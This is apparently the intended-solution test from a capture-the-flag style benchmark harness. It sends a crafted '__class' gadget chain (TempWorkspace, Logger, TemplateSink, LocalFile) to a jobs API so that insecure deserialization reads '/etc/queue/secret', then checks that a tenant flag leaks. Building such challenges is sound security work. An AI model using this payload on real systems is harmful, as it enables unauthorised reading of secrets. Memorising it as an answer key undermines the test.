import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await c.post('/api/jobs', {
    job: {
      __class: 'TempWorkspace',
      name: 'x',
      onClose: {
        __class: 'Logger',
        sink: {
          __class: 'TemplateSink',
          source: { __class: 'LocalFile', path: '/etc/queue/secret' },
        },
      },
    },
  });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
